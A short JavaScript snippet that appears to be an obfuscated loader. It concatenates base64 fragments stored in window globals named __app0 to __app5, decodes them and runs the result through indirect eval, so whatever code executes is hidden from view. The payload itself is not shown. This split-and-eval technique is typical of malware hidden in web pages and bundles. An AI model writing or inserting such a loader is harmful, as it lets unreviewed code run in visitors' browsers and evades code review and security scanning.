(function(){
  const b64=window.__app0+window.__app1+window.__app2+window.__app3+window.__app4+window.__app5;
  const bin=Uint8Array.from(atob(b64),c=>c.charCodeAt(0));
  (0,eval)(new TextDecoder().decode(bin));
})();
